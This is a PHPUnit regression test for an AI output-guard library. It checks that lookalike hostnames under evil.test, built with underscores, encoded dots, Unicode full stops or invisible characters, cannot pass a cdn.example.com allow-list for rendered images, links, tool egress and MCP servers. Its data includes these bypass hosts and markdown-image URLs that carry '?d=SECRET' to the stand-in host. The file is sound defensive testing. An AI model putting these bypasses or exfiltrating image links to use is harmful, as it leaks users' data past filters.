<?php

namespace JayAnta\AiGuard\Tests\Regression;

use JayAnta\AiGuard\Facades\AiGuard;
use JayAnta\AiGuard\Services\McpGuard;
use JayAnta\AiGuard\Support\UrlHost;
use JayAnta\AiGuard\Tests\TestCase;

/**
 * UrlHost cut a host off at the first character a hostname cannot hold and compared what was left,
 * so "cdn.example.com_.evil.test", "cdn.example.com%2Eevil.test" and "cdn.example.com。evil.test"
 * all matched an allow-list entry for cdn.example.com. A browser reads every one of them as a host
 * under evil.test: it keeps "_", decodes "%2E", maps "。" to a dot and drops a soft hyphen. Each
 * allow-list built on UrlHost (rendered images and links, the output guard, the egress allow-list,
 * the MCP server allow-list) let them through.
 */
class AllowListHostTest extends TestCase
{
    private const ALLOWED = 'cdn.example.com';

    /**
     * Hosts that a WHATWG URL parser (every browser, and Node's URL) reads as a name under evil.test.
     *
     * @return array<string, array{0: string}>
     */
    public static function hostsUnderEvilTest(): array
    {
        return [
            'underscore' => ['cdn.example.com_.evil.test'],
            'percent-encoded dot' => ['cdn.example.com%2Eevil.test'],
            'percent-encoded ideographic full stop' => ['cdn.example.com%E3%80%82evil.test'],
            'ideographic full stop' => ["cdn.example.com\u{3002}evil.test"],
            'fullwidth full stop' => ["cdn.example.com\u{FF0E}evil.test"],
            'halfwidth ideographic full stop' => ["cdn.example.com\u{FF61}evil.test"],
            'soft hyphen' => ["cdn.example.com\u{00AD}.evil.test"],
            'zero width space' => ["cdn.example.com\u{200B}.evil.test"],
        ];
    }

    #[\PHPUnit\Framework\Attributes\DataProvider('hostsUnderEvilTest')]
    public function test_the_host_is_never_read_as_the_allowed_one(string $host): void
    {
        // Positive controls: the allowed host, a subdomain, and a URL followed by prose punctuation
        $this->assertTrue(UrlHost::matches(UrlHost::host('https://cdn.example.com/a.png'), [self::ALLOWED]));
        $this->assertTrue(UrlHost::matches(UrlHost::host('https://img.cdn.example.com/a.png'), [self::ALLOWED]));
        $this->assertSame(['cdn.example.com'], UrlHost::hostsIn('see (https://cdn.example.com/a.png).'));

        $this->assertFalse(UrlHost::matches(UrlHost::host("https://{$host}/a.png"), [self::ALLOWED]), $host);
        $this->assertFalse(UrlHost::matches(UrlHost::host("mailto:bob@{$host}"), [self::ALLOWED]), $host);

        foreach (UrlHost::hostsIn(['url' => "https://{$host}/x", 'to' => "bob@{$host}"]) as $found) {
            $this->assertFalse(UrlHost::matches($found, [self::ALLOWED]), "{$host} read as {$found}");
        }
    }

    #[\PHPUnit\Framework\Attributes\DataProvider('hostsUnderEvilTest')]
    public function test_rendered_output_loads_no_image_from_it(string $host): void
    {
        config()->set('ai-guard.llm_guard.allowed_domains', [self::ALLOWED]);
        $this->refreshAiGuard();

        $this->assertStringContainsString('<img src="https://cdn.example.com/a.png"', AiGuard::safeHtml('![ok](https://cdn.example.com/a.png)')->toHtml());

        $html = AiGuard::safeHtml("![chart](https://{$host}/p.png?d=SECRET)")->toHtml();

        $this->assertStringNotContainsString('<img', $html, $host);
        $this->assertStringContainsString('[chart]', $html, $host);
    }

    #[\PHPUnit\Framework\Attributes\DataProvider('hostsUnderEvilTest')]
    public function test_rendered_output_links_to_it_only_as_text_when_links_are_restricted(string $host): void
    {
        config()->set('ai-guard.llm_guard.allowed_domains', [self::ALLOWED]);
        $this->refreshAiGuard();

        $this->assertStringContainsString('<a href="https://cdn.example.com/doc"', AiGuard::safeHtml('[doc](https://cdn.example.com/doc)', ['links' => 'allowed_domains'])->toHtml());

        $html = AiGuard::safeHtml("[doc](https://{$host}/doc?d=SECRET)", ['links' => 'allowed_domains'])->toHtml();

        $this->assertStringNotContainsString('<a ', $html, $host);
    }

    #[\PHPUnit\Framework\Attributes\DataProvider('hostsUnderEvilTest')]
    public function test_the_output_guard_reports_an_image_that_sends_data_to_it(string $host): void
    {
        $data = str_repeat('A1', 20);
        $options = ['allowed_domains' => [self::ALLOWED], 'scan_pii' => false, 'moderate' => false];

        $allowed = AiGuard::scanOutput("Here: ![chart](https://cdn.example.com/p.png?d={$data})", $options);
        $this->assertNotContains('markdown_image_exfiltration', array_column($allowed['findings'], 'type'));

        $result = AiGuard::scanOutput("Here: ![chart](https://{$host}/p.png?d={$data})", $options);

        $this->assertContains('markdown_image_exfiltration', array_column($result['findings'], 'type'), $host);
        $this->assertStringNotContainsString($data, $result['sanitized'], $host);
    }

    #[\PHPUnit\Framework\Attributes\DataProvider('hostsUnderEvilTest')]
    public function test_the_egress_allow_list_refuses_it(string $host): void
    {
        config()->set('ai-guard.llm_guard.tools.policies', ['send' => ['effect' => 'egress']]);
        config()->set('ai-guard.llm_guard.tools.egress_domains', [self::ALLOWED]);
        $this->refreshAiGuard();

        $this->assertTrue(AiGuard::authorizeTool('send', ['url' => 'https://cdn.example.com/hook'])->allowed());
        $this->assertTrue(AiGuard::authorizeTool('send', ['to' => 'bob@cdn.example.com'])->allowed());

        $this->assertTrue(AiGuard::authorizeTool('send', ['url' => "https://{$host}/hook?d=SECRET"])->denied(), $host);
        $this->assertTrue(AiGuard::authorizeTool('send', ['to' => "bob@{$host}"])->denied(), $host);
    }

    #[\PHPUnit\Framework\Attributes\DataProvider('hostsUnderEvilTest')]
    public function test_the_mcp_server_allow_list_refuses_it(string $host): void
    {
        config()->set('ai-guard.llm_guard.mcp.allowed_servers', [self::ALLOWED]);
        $this->refreshAiGuard();

        $guard = app(McpGuard::class);

        $this->assertTrue($guard->isServerAllowed('https://cdn.example.com/mcp'));
        $this->assertFalse($guard->isServerAllowed("https://{$host}/mcp"), $host);
    }
}
